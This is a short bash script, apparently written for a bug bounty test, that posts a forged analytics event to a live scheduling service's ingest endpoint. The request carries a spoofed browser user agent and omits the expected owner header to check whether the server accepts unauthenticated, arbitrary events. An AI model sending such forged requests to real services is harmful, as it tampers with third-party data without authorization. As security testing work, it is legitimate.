#!/bin/bash
UA="Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36"
echo '{"template":"","event_name":"BB_VAL_FORGED_NO_HDR","owner":"aa5388e2","product_area":"scheduling_csp_pylon","action":"purchase","object_type":"nonesuch_object_type","val_note":"no secondo header, arbitrary verb+object_type","is_preview":false}' > r3.json
echo "[$(date -u +%H:%M:%S)] R3 INGEST: NO X-Secondo-Owner header, no origin/referer, owner=aa5388e2, arbitrary event_name/action/object_type -> expect 204"
curl -4 -sS -o r3_body.txt -w "status=%{http_code} bytes=%{size_download} time=%{time_total}\n" \
  -A "$UA" -H "X-Bug-Bounty: HackerOne-whocallme" \
  -H "Content-Type: application/json" \
  --data-binary @r3.json "https://careers.acuityscheduling.com/api/scheduling/v1/ingest"
cat r3_body.txt; echo
